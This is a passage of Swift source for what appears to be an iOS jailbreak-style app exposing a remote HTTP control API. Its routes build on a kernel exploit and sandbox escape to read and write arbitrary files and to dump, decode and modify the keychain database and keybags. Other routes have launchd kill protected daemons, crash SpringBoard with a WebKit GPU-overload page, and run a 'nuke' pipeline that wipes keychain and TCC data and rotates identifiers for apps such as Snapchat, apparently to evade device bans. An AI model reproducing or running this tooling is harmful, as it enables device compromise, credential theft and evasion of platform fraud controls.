                globallogger.log("[remote] vfs/open: preparing app-action environment (exploit → sbx → vfs)")
                GeckoManager.shared.prepareForAppAction { success, error in
                    globallogger.log("[remote] vfs/open: \(success ? "ENVIRONMENT READY" : "FAILED — \(error ?? "?")")")
                }
            }
            return ok(["accepted": true, "note": "poll GET /vfs/state until environment=true"])
        case ("GET", "/vfs/state"):
            var payload: [String: Any] = [:]
            DispatchQueue.main.sync {
                let m = GeckoManager.shared
                payload = ["ds": m.dsready, "sbx": m.sbxready, "vfs": m.vfsready,
                           "lease": m.appActionLeaseActive, "environment": m.appActionEnvironmentReady]
            }
            return ok(payload)
        case ("POST", "/vfs/close"):
            DispatchQueue.main.async {
                globallogger.log("[remote] vfs/close: tearing down app-action environment")
                GeckoManager.shared.teardownAppAction { success, error in
                    globallogger.log("[remote] vfs/close: \(success ? "torn down" : "FAILED — \(error ?? "?")")")
                }
            }
            return ok(["accepted": true, "note": "poll GET /vfs/state"])
        case ("POST", "/vfs/access"):
            guard let p = req.query["path"], !p.isEmpty else {
                return err(400, ["error": "missing path"])
            }
            let writable = (req.query["writable"] ?? "1") == "1"
            guard GeckoManager.shared.vfsready else {
                return err(409, ["error": "vfs not ready — POST /vfs/open first"])
            }
            let rc = vfs_make_accessible(p, writable)
            globallogger.log("[remote] vfs/access \(p) writable=\(writable) rc=\(rc)")
            return ok(["path": p, "writable": writable, "rc": rc])
        case ("POST", "/vfs/mv"):
            // in-place rename (no copy). Native first (post-sbx), kernel
            // overwrite is NOT used — rename is atomic within one volume.
            guard let from = req.query["from"], let to = req.query["to"],
                  !from.isEmpty, !to.isEmpty else {
                return err(400, ["error": "missing from/to"])
            }
            let fm = FileManager.default
            do {
                try fm.moveItem(atPath: from, toPath: to)
                globallogger.log("[remote] vfs/mv OK \(from) -> \(to)")
                return ok(["from": from, "to": to, "moved": true])
            } catch {
                globallogger.log("[remote] vfs/mv FAILED \(from) -> \(to): \(error.localizedDescription)")
                return err(500, ["error": error.localizedDescription, "from": from, "to": to])
            }
        case ("POST", "/vfs/write"):
            guard let p = req.query["path"], !p.isEmpty else {
                return err(400, ["error": "missing path"])
            }
            do {
                if req.query["append"] == "1" {
                    // chunked upload path (kernelcache push): body appended;
                    // creates the file when absent.
                    if !FileManager.default.fileExists(atPath: p) {
                        FileManager.default.createFile(atPath: p, contents: nil)
                    }
                    let handle = try FileHandle(forWritingTo: URL(fileURLWithPath: p))
                    defer { try? handle.close() }
                    _ = try handle.seekToEnd()
                    try handle.write(contentsOf: req.body)
                } else {
                    try req.body.write(to: URL(fileURLWithPath: p))
                }
                globallogger.log("[remote] vfs/write \(p) \(req.body.count) bytes\(req.query["append"] == "1" ? " (append)" : "")")
                return ok(["path": p, "written": req.body.count])
            } catch {
                return err(500, ["error": error.localizedDescription, "path": p])
            }
        case ("POST", "/vfs/kill"):
            guard let pidS = req.query["pid"], let pid = Int32(pidS), pid > 10 else {
                return err(400, ["error": "missing/invalid pid"])
            }
            let rc = kill(pid, SIGKILL)
            let why = String(cString: strerror(errno))
            globallogger.log("[remote] vfs/kill pid=\(pid) rc=\(rc) errno=\(why)")
            return ok(["pid": pid, "rc": rc, "errno": rc == 0 ? nil : why])
        case ("POST", "/vfs/launchdkill"):
            // Same privileged path the Nuke uses: one launchd RemoteCall
            // session makes launchd itself SIGKILL its protected daemons
            // (identity re-verified against the kernel proc at call time).
            // One session per boot (quarantined afterwards — reboot to reuse).
            guard GeckoManager.shared.dsready else {
                return err(409, ["error": "kernel primitive not armed — POST /vfs/open first"])
            }
            if RemoteCall.launchdRemoteCallRequiresReboot() {
                return err(409, ["error": "launchd RemoteCall quarantined for this boot — reboot required"])
            }
            guard let obj = try? JSONSerialization.jsonObject(with: req.body) as? [String: Any],
                  let arr = obj["targets"] as? [[String: Any]], !arr.isEmpty, arr.count <= 16 else {
                return err(400, ["error": "expected json {\"targets\":[{\"pid\":N,\"kaddr\":\"0x..\",\"name\":\"..\"}]}"])
            }
            let nameStride = 64
            var pids = [Int32](), procs = [UInt64](), names = [CChar]()
            for t in arr {
                guard let pid = t["pid"] as? Int, pid > 1,
                      let ks = t["kaddr"] as? String,
                      let kaddr = UInt64(ks.hasPrefix("0x") ? String(ks.dropFirst(2)) : ks, radix: 16),
                      let name = t["name"] as? String, !name.isEmpty, name != "launchd",
                      name.utf8.count < nameStride else {
                    return err(400, ["error": "bad target", "target": t])
                }
                pids.append(Int32(pid))
                procs.append(kaddr)
                var buf = [CChar](repeating: 0, count: nameStride)
                for (i, b) in name.utf8.prefix(nameStride - 1).enumerated() {
                    buf[i] = Int8(bitPattern: b)
                }
                names.append(contentsOf: buf)
            }
            var actions = [Int32](repeating: 0, count: pids.count)
            var killRCs = [Int32](repeating: 0, count: pids.count)
            var cleanupRC: Int32 = 0
            var rebootRequired = false
            let targetCount = Int32(pids.count)
            let sessionRC = pids.withUnsafeMutableBufferPointer { pb in
                procs.withUnsafeMutableBufferPointer { prb in
                    names.withUnsafeMutableBufferPointer { nb in
                        actions.withUnsafeMutableBufferPointer { ab in
                            killRCs.withUnsafeMutableBufferPointer { kb in
                                rc_launchd_kill_batch_checked(
                                    pb.baseAddress, prb.baseAddress, nb.baseAddress,
                                    Int32(nameStride), targetCount,
                                    ab.baseAddress, kb.baseAddress,
                                    &cleanupRC, &rebootRequired)
                            }
                        }
                    }
                }
            }
            globallogger.log("[remote] vfs/launchdkill session=\(sessionRC) actions=\(actions) kill_rcs=\(killRCs) cleanup=\(cleanupRC) rebootRequired=\(rebootRequired)")
            return ok(["session_rc": sessionRC, "actions": actions, "kill_rcs": killRCs,
                       "cleanup_rc": cleanupRC, "reboot_required": rebootRequired,
                       "note": "action codes: 0=not_attempted 1=already_exited 2=remote_called 3=identity_inconsistent 4=transport_failed"])

        // MARK: Keychain routes (read explorer + guarded raw SQL)

        case ("GET", "/keychain/status"):
            guard let dbPath = Self.kcResolveDB() else {
                return err(404, ["error": "no keychain-2.db under \(Self.kcDir)"])
            }
            var files: [[String: Any]] = []
            let fm = FileManager.default
            for suffix in ["", "-wal", "-shm"] {
                let p = dbPath + suffix
                var st = stat()
                if stat(p, &st) == 0 {
                    files.append(["name": (p as NSString).lastPathComponent,
                                  "size": st.st_size, "mtime": st.st_mtimespec.tv_sec])
                }
            }
            var payload: [String: Any] = ["db": dbPath, "files": files, "vfs": GeckoManager.shared.vfsready]
            let (db, _, openErr) = Self.kcOpen(readOnly: true)
            if let db {
                var counts: [String: Int] = [:]
                for t in ["genp", "inet", "cert", "keys"] {
                    var stmt: OpaquePointer?
                    if sqlite3_prepare_v2(db, "SELECT COUNT(*) FROM \"\(t)\"", -1, &stmt, nil) == SQLITE_OK {
                        if sqlite3_step(stmt) == SQLITE_ROW { counts[t] = Int(sqlite3_column_int64(stmt, 0)) }
                        sqlite3_finalize(stmt)
                    }
                }
                var check = "unknown"
                var stmt: OpaquePointer?
                if sqlite3_prepare_v2(db, "PRAGMA quick_check", -1, &stmt, nil) == SQLITE_OK {
                    if sqlite3_step(stmt) == SQLITE_ROW, let c = sqlite3_column_text(stmt, 0) {
                        check = String(cString: c)
                    }
                    sqlite3_finalize(stmt)
                }
                payload["counts"] = counts
                payload["quick_check"] = check
                sqlite3_close(db)
            } else {
                payload["open_error"] = openErr ?? "?"
            }
            return ok(payload)
        case ("GET", "/keychain/schema"):
            let (db, dbPath, errStr) = Self.kcOpen(readOnly: true)
            guard let db else { return err(503, ["error": errStr ?? "open failed"]) }
            defer { sqlite3_close(db) }
            var stmt: OpaquePointer?
            guard sqlite3_prepare_v2(db, "SELECT type, name, sql FROM sqlite_master ORDER BY type, name", -1, &stmt, nil) == SQLITE_OK, let stmt else {
                return err(500, ["error": String(cString: sqlite3_errmsg(db)), "db": dbPath])
            }
            var objects: [[String: Any]] = []
            while sqlite3_step(stmt) == SQLITE_ROW, objects.count < 200 {
                objects.append([
                    "type": String(cString: sqlite3_column_text(stmt, 0)),
                    "name": String(cString: sqlite3_column_text(stmt, 1)),
                    "sql": sqlite3_column_text(stmt, 2).map { String(cString: $0) } ?? NSNull(),
                ])
            }
            sqlite3_finalize(stmt)
            return ok(["db": dbPath, "objects": objects])
        case ("GET", "/keychain/query"):
            guard let table = req.query["table"], Self.kcTables.contains(table) else {
                return err(400, ["error": "table must be one of \(Self.kcTables.sorted())"])
            }
            let limit = min(Int(req.query["limit"] ?? "") ?? 100, 1000)
            let offset = max(Int(req.query["offset"] ?? "") ?? 0, 0)
            var whereClause = ""
            if let w = req.query["where"], !w.isEmpty {
                guard w.allSatisfy({ c in c.isLetter || c.isNumber || " ='\"<>().,%_*-".contains(c) }) else {
                    return err(400, ["error": "where contains disallowed characters"])
                }
                whereClause = " WHERE \(w)"
            }
            let (db, dbPath, errStr) = Self.kcOpen(readOnly: true)
            guard let db else { return err(503, ["error": errStr ?? "open failed"]) }
            defer { sqlite3_close(db) }
            var stmt: OpaquePointer?
            let sql = "SELECT rowid, * FROM \"\(table)\"\(whereClause) LIMIT \(limit) OFFSET \(offset)"
            guard sqlite3_prepare_v2(db, sql, -1, &stmt, nil) == SQLITE_OK, let stmt else {
                return err(400, ["error": String(cString: sqlite3_errmsg(db)), "sql": sql])
            }
            defer { sqlite3_finalize(stmt) }
            let ncols = sqlite3_column_count(stmt)
            var cols: [String] = []
            for c in 0..<ncols { cols.append(String(cString: sqlite3_column_name(stmt, c))) }
            var rows: [[Any]] = []
            while sqlite3_step(stmt) == SQLITE_ROW, rows.count < limit {
                rows.append((0..<ncols).map { Self.kcJSONValue(stmt, $0) })
            }
            return ok(["db": dbPath, "sql": sql, "columns": cols, "rows": rows, "count": rows.count])
        case ("GET", "/keychain/row"):
            guard let table = req.query["table"], Self.kcTables.contains(table),
                  let rowidS = req.query["rowid"], let rowid = Int64(rowidS) else {
                return err(400, ["error": "need table (genp|inet|cert|keys) and rowid"])
            }
            let (db, dbPath, errStr) = Self.kcOpen(readOnly: true)
            guard let db else { return err(503, ["error": errStr ?? "open failed"]) }
            defer { sqlite3_close(db) }
            var stmt: OpaquePointer?
            guard sqlite3_prepare_v2(db, "SELECT * FROM \"\(table)\" WHERE rowid=?", -1, &stmt, nil) == SQLITE_OK, let stmt else {
                return err(500, ["error": String(cString: sqlite3_errmsg(db))])
            }
            defer { sqlite3_finalize(stmt) }
            sqlite3_bind_int64(stmt, 1, rowid)
            guard sqlite3_step(stmt) == SQLITE_ROW else {
                return err(404, ["error": "no such row", "table": table, "rowid": rowid])
            }
            var row: [String: Any] = [:]
            for c in 0..<sqlite3_column_count(stmt) {
                let name = String(cString: sqlite3_column_name(stmt, c))
                if sqlite3_column_type(stmt, c) == SQLITE_BLOB {
                    let p = sqlite3_column_blob(stmt, c)
                    let n = Int(sqlite3_column_bytes(stmt, c))
                    row[name] = (p != nil && n > 0) ? Self.kcDecodeBlob(Data(bytes: p!, count: n)) : ["len": 0]
                } else {
                    row[name] = Self.kcJSONValue(stmt, c)
                }
            }
            return ok(["db": dbPath, "table": table, "rowid": rowid, "row": row])
        case ("GET", "/keychain/blob"):
            guard let table = req.query["table"], Self.kcTables.contains(table),
                  let rowidS = req.query["rowid"], let rowid = Int64(rowidS),
                  let col = req.query["col"],
                  col.allSatisfy({ $0.isLetter || $0.isNumber || $0 == "_" }) else {
                return err(400, ["error": "need table, rowid, col"])
            }
            let (db, _, errStr) = Self.kcOpen(readOnly: true)
            guard let db else { return err(503, ["error": errStr ?? "open failed"]) }
            defer { sqlite3_close(db) }
            var stmt: OpaquePointer?
            guard sqlite3_prepare_v2(db, "SELECT \"\(col)\" FROM \"\(table)\" WHERE rowid=?", -1, &stmt, nil) == SQLITE_OK, let stmt else {
                return err(400, ["error": String(cString: sqlite3_errmsg(db))])
            }
            defer { sqlite3_finalize(stmt) }
            sqlite3_bind_int64(stmt, 1, rowid)
            guard sqlite3_step(stmt) == SQLITE_ROW,
                  let p = sqlite3_column_blob(stmt, 0) else {
                return err(404, ["error": "no row/blob"])
            }
            var d = Data(bytes: p, count: Int(sqlite3_column_bytes(stmt, 0)))
            if d.count > 4_000_000 { d = d.prefix(4_000_000) }
            return (200, d, "application/octet-stream")
        case ("GET", "/keychain/decode"):
            guard let hexStr = req.query["hex"], !hexStr.isEmpty,
                  hexStr.count % 2 == 0, hexStr.count <= 8192,
                  hexStr.allSatisfy({ $0.isHexDigit }) else {
                return err(400, ["error": "need even-length hex (≤4KB)"])
            }
            let chars = Array(hexStr.lowercased())
            var data = Data(capacity: chars.count / 2)
            var i = 0
            while i + 1 < chars.count {
                guard let hi = chars[i].hexDigitValue, let lo = chars[i + 1].hexDigitValue else {
                    return err(400, ["error": "bad hex digit at offset \(i)"])
                }
                data.append(UInt8(hi << 4 | lo))
                i += 2
            }
            return ok(Self.kcDecodeBlob(data))
        case ("GET", "/keychain/keybag"):
            let file = req.query["file"] ?? "system.kb"
            guard file.allSatisfy({ $0.isLetter || $0.isNumber || $0 == "." || $0 == "-" || $0 == "_" }),
                  !file.contains("..") else {
                return err(400, ["error": "bad file name"])
            }
            let path = "\(Self.kcDir)/Keybags/\(file)"
            var data: Data?
            if let d = try? Data(contentsOf: URL(fileURLWithPath: path)) { data = d }
            if data == nil, GeckoManager.shared.vfsready { data = GeckoManager.shared.vfsread(path: path, maxSize: 1_048_576) }
            guard let d = data, !d.isEmpty else {
                return err(404, ["error": "unreadable", "path": path])
            }
            var payload: [String: Any] = ["path": path]
            for (k, v) in Self.kcWalkKeybag(d) { payload[k] = v }
            return ok(payload)
        case ("POST", "/keychain/sql"):
            guard let obj = try? JSONSerialization.jsonObject(with: req.body) as? [String: Any],
                  let sql = obj["sql"] as? String, !sql.isEmpty else {
                return err(400, ["error": "expected json {\"sql\":\"...\", \"rw\":false}"])
            }
            let rw = (obj["rw"] as? Bool) ?? false
            let (db, dbPath, errStr) = Self.kcOpen(readOnly: !rw)
            guard let db else { return err(503, ["error": errStr ?? "open failed"]) }
            defer { sqlite3_close(db) }
            var stmt: OpaquePointer?
            guard sqlite3_prepare_v2(db, sql, -1, &stmt, nil) == SQLITE_OK, let stmt else {
                return err(400, ["error": String(cString: sqlite3_errmsg(db))])
            }
            defer { sqlite3_finalize(stmt) }
            let ncols = sqlite3_column_count(stmt)
            var cols: [String] = []
            for c in 0..<ncols { cols.append(String(cString: sqlite3_column_name(stmt, c))) }
            var rows: [[Any]] = []
            var rc: Int32 = SQLITE_OK
            while rows.count < 1000 {
                rc = sqlite3_step(stmt)
                if rc == SQLITE_ROW {
                    rows.append((0..<ncols).map { Self.kcJSONValue(stmt, $0) })
                } else { break }
            }
            let changes = sqlite3_changes(db)
            globallogger.log("[remote] keychain/sql rw=\(rw) rows=\(rows.count) changes=\(changes) sql=\(sql.prefix(120))")
            return ok(["db": dbPath, "rw": rw, "columns": cols, "rows": rows,
                       "rows_truncated": rows.count >= 1000,
                       "changes": changes,
                       "final_rc": rc == SQLITE_DONE ? "DONE" : "ROW/STOP(\(rc))"])
        case ("GET", "/vfs/whoami"):
            var payload: [String: Any] = [
                "uid": getuid(),
                "home": NSHomeDirectory(),
                "bundle": Bundle.main.bundleURL.path,
            ]
            if let exe = Bundle.main.executableURL { payload["executable"] = exe.path }
            if let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask).first {
                payload["documents"] = docs.path
            }
            return ok(payload)
        case ("GET", "/vfs/stat"):
            guard let p = req.query["path"], !p.isEmpty else {
                return err(400, ["error": "missing path"])
            }
            return ok(Self.vfsStat(p))
        case ("GET", "/vfs/list"):
            guard let p = req.query["path"], !p.isEmpty else {
                return err(400, ["error": "missing path"])
            }
            let cap = Int(req.query["cap"] ?? "") ?? 5000
            // Hybrid (the proven Nuke method): native readdir after sbx escape,
            // kernel name-cache listdir as fallback for sandbox-foreign trees.
            var items: [[String: Any]] = []
            var source = "native"
            var nativeNames: [String]? = try? FileManager.default.contentsOfDirectory(atPath: p)
            if nativeNames == nil, GeckoManager.shared.vfsready,
               let kern = GeckoManager.shared.vfslistdir(path: p) {
                nativeNames = kern.map { $0.name }
                source = "kernvfs"
            }
            guard var names = nativeNames else {
                return err(404, ["error": "cannot list", "path": p])
            }
            names.sort()
            for n in names.prefix(max(1, cap)) {
                items.append(Self.vfsStat((p as NSString).appendingPathComponent(n), name: n))
            }
            return ok(["path": p, "source": source, "count": items.count,
                       "truncated": names.count > items.count, "entries": items])
        case ("GET", "/vfs/read"):
            guard let p = req.query["path"], !p.isEmpty else {
                return err(400, ["error": "missing path"])
            }
            var d: Data?
            var source = "native"
            if let data = try? Data(contentsOf: URL(fileURLWithPath: p)) {
                d = data
            } else if GeckoManager.shared.vfsready {
                source = "kernvfs"
                var fsz = vfs_filesize(p)
                if fsz <= 0 { fsz = vfs_read_filesize(p) }
                if fsz > 0 {
                    let want = min(Int(fsz), 4_000_000)
                    var buf = [UInt8](repeating: 0, count: want)
                    let n = vfs_read(p, &buf, want, 0)
                    d = n > 0 ? Data(buf.prefix(Int(n))) : nil
                }
            }
            guard var data = d else {
                return err(404, ["error": "unreadable (and kernel vfs unavailable or failed)", "path": p])
            }
            if let offS = req.query["off"], let off = Int(offS) {
                let len = Int(req.query["len"] ?? "") ?? (data.count - off)
                let hi = min(off + len, data.count)
                data = off < hi ? data.subdata(in: off..<hi) : Data()
            }
            if data.count > 4_000_000 { data = data.prefix(4_000_000) }
            _ = source
            return (200, data, "application/octet-stream")
        case ("GET", "/vfs/readstr"):
            guard let p = req.query["path"], !p.isEmpty else {
                return err(400, ["error": "missing path"])
            }
            guard let data = try? Data(contentsOf: URL(fileURLWithPath: p)),
                  !data.isEmpty else {
                return err(404, ["error": "unreadable natively; use /vfs/read (kernel) for sandbox-foreign paths", "path": p])
            }
            let maxLen = Int(req.query["max"] ?? "") ?? 262_144
            let d = data.prefix(max(1, maxLen))
            let text = String(data: d, encoding: .utf8) ?? String(data: d, encoding: .ascii) ?? "<binary \(d.count) bytes>"
            return ok(["path": p, "size": data.count, "truncated": data.count > d.count, "text": text])
        case ("GET", "/vfs/plist"):
            guard let p = req.query["path"], !p.isEmpty else {
                return err(400, ["error": "missing path"])
            }
            // native first; kernel-vfs fallback for installd-owned/sandbox-foreign files
            var data = try? Data(contentsOf: URL(fileURLWithPath: p))
            if (data == nil || data?.isEmpty == true), GeckoManager.shared.vfsready,
               let kern = GeckoManager.shared.vfsread(path: p, maxSize: 4_000_000) {
                data = kern
            }
            guard let bytes = data, !bytes.isEmpty else {
                return err(404, ["error": "unreadable (native + kernel vfs both failed)", "path": p])
            }
            if let pl = try? PropertyListSerialization.propertyList(from: bytes, options: [], format: nil) {
                return ok(["path": p, "size": bytes.count, "plist": Self.plistToJSON(pl)])
            }
            let snippet = String(data: bytes.prefix(512), encoding: .utf8) ?? "<binary>"
            return err(422, ["error": "not a plist", "path": p, "head": snippet])
        case ("GET", "/vfs/find"):
            guard let root = req.query["path"], !root.isEmpty else {
                return err(400, ["error": "missing path (search root)"])
            }
            let needle = (req.query["name"] ?? "").lowercased()
            let maxDepth = Int(req.query["depth"] ?? "") ?? 6
            let maxResults = Int(req.query["max"] ?? "") ?? 500
            let budget = Double(req.query["budget"] ?? "") ?? 10.0
            let deadline = Date().addingTimeInterval(budget)
            var results: [[String: Any]] = []
            let fm = FileManager.default
            // readdir through the same hybrid path as /vfs/list
            func readDir(_ dir: String) -> [String]? {
                if let names = try? fm.contentsOfDirectory(atPath: dir) { return names }
                if GeckoManager.shared.vfsready,
                   let kern = GeckoManager.shared.vfslistdir(path: dir) {
                    return kern.map { $0.name }
                }
                return nil
            }
            func walk(_ dir: String, _ depth: Int) {
                if depth > maxDepth || results.count >= maxResults || Date() > deadline { return }
                guard let names = readDir(dir) else { return }
                for n in names {
                    if results.count >= maxResults || Date() > deadline { return }
                    let full = (dir as NSString).appendingPathComponent(n)
                    if needle.isEmpty || n.lowercased().contains(needle) {
                        results.append(Self.vfsStat(full, name: n))
                    }
                    var isDir: ObjCBool = false
                    if fm.fileExists(atPath: full, isDirectory: &isDir), isDir.boolValue {
                        walk(full, depth + 1)
                    } else if !fm.fileExists(atPath: full), GeckoManager.shared.vfsready,
                              let kern = GeckoManager.shared.vfslistdir(path: full), !kern.isEmpty {
                        // native stat denied but kernel listdir works → dir
                        walk(full, depth + 1)
                    }
                }
            }
            walk(root, 0)
            let timedOut = Date() > deadline
            return ok(["root": root, "name": needle, "results": results.count,
                       "truncated": results.count >= maxResults || timedOut,
                       "timed_out": timedOut, "entries": results])
        case ("POST", "/settings/anchor"):
            // R32: force the plane walk's anchor. With the anchor set to a
            // CamIn service, the anchor-side sweep starts AT it — the
            // vt-window check hits at depth 0 and the walker confirms.
            guard let obj = try? JSONSerialization.jsonObject(with: req.body) as? [String: Any] else {
                return err(400, ["error": "bad json body"])
            }
            if let clear = obj["clear"] as? Bool, clear {
                ioreg_set_anchor(0)
                globallogger.log("[remote] anchor cleared (auto-anchor restored)")
                return ok(["cleared": true])
            }
            guard let valueStr = obj["value"] as? String else {
                return err(400, ["error": "expected json {\"value\":\"0x...\"} or {\"clear\":true}"])
            }
            var s = valueStr.trimmingCharacters(in: .whitespaces)
            if s.hasPrefix("0x") || s.hasPrefix("0X") { s.removeFirst(2) }
            guard let v = UInt64(s, radix: 16) else {
                return err(400, ["error": "not a hex number: \(s)"])
            }
            ioreg_set_anchor(v)
            globallogger.log("[remote] anchor forced to 0x\(String(v, radix: 16))")
            return ok(["anchor": String(format: "0x%llx", v)])
        case ("POST", "/action/procctl"):
            DispatchQueue.main.async { NotificationCenter.default.post(name: .geckoRemoteProcCtl, object: nil) }
            return ok(["accepted": true, "action": "procctl", "note": "output lands in /logs"])
        case ("POST", "/action/nuke"):
            // body {"app":"Snapchat", "attest":false} → runs the SAME nuke
            // pipeline as the UI buttons, through ContentView's lease path.
            guard let obj = try? JSONSerialization.jsonObject(with: req.body) as? [String: Any],
                  let app = obj["app"] as? String, !app.isEmpty else {
                return err(400, ["error": "expected json {\"app\":\"<target label>\", \"attest\":false}"])
            }
            let attest = (obj["attest"] as? Bool) ?? false
            let app_ = app, attest_ = attest
            DispatchQueue.main.async {
                globallogger.log("[remote] nuke requested via API: \(app_) attest=\(attest_)")
                NotificationCenter.default.post(
                    name: .geckoRemoteNuke,
                    object: nil,
                    userInfo: ["app": app_, "attest": attest_]
                )
            }
            return ok(["accepted": true, "action": "nuke", "app": app, "attest": attest,
                       "note": "poll GET /action/nuke/status for the verdict"])
        case ("GET", "/action/nuke/status"):
            // Parses the nuke trace file into a structured verdict.
            // state: idle | running | completed | failed
            let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask).first
            let tracePath = docs?.appendingPathComponent("gecko_nuke_reboot_trace.txt")
            guard let tracePath,
                  let raw = try? String(contentsOf: tracePath, encoding: .utf8),
                  !raw.isEmpty else {
                return ok(["state": "idle", "verdict": nil])
            }
            let lines = raw.components(separatedBy: "\n").filter { !$0.isEmpty }
            guard let last = lines.last else {
                return ok(["state": "idle", "verdict": nil])
            }

            // Parse the COMPLETE line: "COMPLETE sysOK=true errors=0"
            if last.contains("COMPLETE") {
                let sysOK = last.contains("sysOK=true")
                let errorMatch = last.range(of: "errors=(\\d+)", options: .regularExpression)
                let errorCount = errorMatch.flatMap { Int(last[$0].dropFirst("errors=".count)) } ?? -1

                // Derive human-readable verdict (mirrors the UI banner logic)
                let verdict: String
                if sysOK && errorCount == 0 {
                    verdict = "SUCCESS"
                } else if sysOK {
                    verdict = "SUCCESS_WITH_ERRORS"
                } else {
                    verdict = "FAILED"
                }

                // Extract key metrics from the trace
                var metrics: [String: Any] = [:]
                for line in lines {
                    if line.contains("END 020_KEYCHAIN_FIRST") {
                        if let m = line.range(of: "deleted=(\\d+)", options: .regularExpression) {
                            metrics["keychain_deleted"] = Int(line[m].dropFirst("deleted=".count)) ?? 0
                        }
                    }
                    if line.contains("END 030_CONTAINERS_FIRST") {
                        if let m = line.range(of: "matched=(\\d+)", options: .regularExpression) {
                            metrics["containers_matched"] = Int(line[m].dropFirst("matched=".count)) ?? 0
                        }
                    }
                    if line.contains("END 085_CONTAINER_UUID_ROTATE") {
                        if let m = line.range(of: "rotated=(\\d+)", options: .regularExpression) {
                            metrics["containers_rotated"] = Int(line[m].dropFirst("rotated=".count)) ?? 0
                        }
                    }
                    if line.contains("END 100_SINGLE_LAUNCHD") {
                        metrics["idfv"] = line.contains("idfv=true")
                        metrics["gestalt_runtime"] = line.contains("gestalt_runtime=true")
                    }
                    if line.contains("END 061_TCC_FIRST") {
                        if let m = line.range(of: "deleted=(\\d+)", options: .regularExpression) {
                            metrics["tcc_deleted"] = Int(line[m].dropFirst("deleted=".count)) ?? 0
                        }
                        metrics["tcc_ok"] = line.contains("ok=true")
                    }
                    if line.contains("END 110_PRIMITIVE_TEARDOWN") {
                        metrics["teardown_clean"] = line.contains("error=none")
                    }
                    if line.contains("REQUEST app=") {
                        if let m = line.range(of: "app=(\\S+)", options: .regularExpression) {
                            metrics["app"] = String(line[m].dropFirst("app=".count))
                        }
                    }
                }

                // Total duration from the first and last timestamps
                if let first = lines.first,
                   let firstMs = Int(first.drop { !$0.isNumber }.prefix { $0 != "m" }),
                   let lastMs = Int(last.drop { !$0.isNumber }.prefix { $0 != "m" }) {
                    metrics["duration_s"] = String(format: "%.1f", Double(lastMs - firstMs) / 1000.0)
                }

                // Count errors from the trace
                var errorDetails: [String] = []
                for line in lines {
                    if line.contains("err:") {
                        let detail = line.components(separatedBy: "err: ").last ?? line
                        errorDetails.append(String(detail.prefix(120)))
                    }
                }
                if !errorDetails.isEmpty {
                    metrics["error_details"] = errorDetails
                }

                return ok(["state": "completed", "verdict": verdict,
                           "sysOK": sysOK, "errors": errorCount, "metrics": metrics])
            }

            // No COMPLETE line — check if it's running (REQUEST exists but no COMPLETE)
            if lines.contains(where: { $0.contains("REQUEST app=") }) {
                // running: report current phase
                let phaseLines = lines.filter { $0.contains("BEGIN ") }
                let currentPhase = phaseLines.last?
                    .components(separatedBy: "BEGIN ").last?
                    .components(separatedBy: " ").first ?? "unknown"
                return ok(["state": "running", "current_phase": currentPhase])
            }

            return ok(["state": "idle", "verdict": nil])
        case ("POST", "/action/respring"):
            // GPU overload respring (same mechanism as the UI's respring
            // button): load the WebKit compositing-bomb HTML into a
            // full-screen WKWebView. No kernel primitive, no launchd
            // session, no sandbox escape — the extreme CSS transforms
            // crash backboardd's GPU pipeline and iOS restarts SpringBoard.
            DispatchQueue.main.async {
                globallogger.log("[remote] respring: loading GPU overload WebView")
                let webView = WKWebView()
                webView.loadHTMLString(respringdoc, baseURL: nil)
                if let window = UIApplication.shared.connectedScenes
                    .compactMap({ ($0 as? UIWindowScene)?.keyWindow })
                    .first {
                    webView.frame = window.bounds
                    window.addSubview(webView)
                    globallogger.log("[remote] respring: WebView attached to window")
                } else {
                    globallogger.log("[remote] respring: no key window — WebView loaded detached (may not trigger)")
                }
            }
            return ok(["accepted": true, "note": "GPU overload respring; ~5-10s"])
        case ("POST", "/action/hostprobe"):
            DispatchQueue.main.async { NotificationCenter.default.post(name: .geckoRemoteHostProbe, object: nil) }
            return ok(["accepted": true, "action": "hostprobe", "note": "output lands in /logs"])
        case ("POST", "/settings/download"):
            var overrideURL: String?
            if let obj = try? JSONSerialization.jsonObject(with: req.body) as? [String: Any],
               let u = obj["url"] as? String, !u.isEmpty {
                overrideURL = u
            }
            let urlOpt = overrideURL
            DispatchQueue.global(qos: .userInitiated).async {
                if let url = urlOpt {
                    globallogger.log("[remote] kernelcache direct fetch + XPF resolve starting: \(url)")
                    let okResult = dlkerncache_url(url)
                    let saved = UserDefaults.standard.object(forKey: "gecko.kernprocoff")
                    globallogger.log("[remote] dlkerncache_url rc=\(okResult) saved_kernprocoff=\(saved.map { "\($0)" } ?? "nil")")
                } else {
                    globallogger.log("[remote] kernelcache download + XPF offset resolve starting")
                    let okResult = dlkerncache()
                    let saved = UserDefaults.standard.object(forKey: "gecko.kernprocoff")
                    globallogger.log("[remote] dlkerncache rc=\(okResult) saved_kernprocoff=\(saved.map { "\($0)" } ?? "nil")")
                }
            }
            return ok(["accepted": true, "action": "download",
                       "note": urlOpt != nil
                           ? "direct fetch from provided url; watch /logs"
                           : "libgrab path; for modern (.aea OTA) builds pass {\"url\":\"http://workstation:port/kernelcache\"}"])
        case ("POST", "/settings/clear"):
            UserDefaults.standard.removeObject(forKey: "gecko.kernelcache_path")
            UserDefaults.standard.removeObject(forKey: "gecko.kernelcache_size")
            UserDefaults.standard.removeObject(forKey: "gecko.kernprocoff")
            let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask).first
            var removed: [String] = []
            if let docs,
               let names = try? FileManager.default.contentsOfDirectory(atPath: docs.path) {
                for n in names where n.hasPrefix("kernelcache") {
                    try? FileManager.default.removeItem(at: docs.appendingPathComponent(n))
                    removed.append(n)
                }
            }
            globallogger.log("[remote] kernelcache data cleared (removed \(removed.count) file(s); kernprocoff key removed)")
            return ok(["cleared": true, "removed_files": removed])
        case ("POST", "/settings/kernprocoff"):
            return seedKernprocoff(req.body)
        default:
            return err(404, ["error": "no such route", "path": req.path])
        }
    }

    private func statusPayload() -> (Int, Data, String?) {
        let savedOff: Any
        if let n = UserDefaults.standard.object(forKey: "gecko.kernprocoff") as? NSNumber {
            savedOff = String(format: "0x%llx", n.uint64Value)
        } else {
            savedOff = NSNull()
        }
        let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask).first
        let hasKcache = docs.map { FileManager.default.fileExists(atPath: $0.appendingPathComponent("kernelcache").path) } ?? false
        return ok([
            "ready": ds_is_ready(),
            "kernel_base": ds_is_ready() ? String(format: "0x%llx", ds_get_kernel_base()) : NSNull(),
            "kernel_slide": ds_is_ready() ? String(format: "0x%llx", ds_get_kernel_slide()) : NSNull(),
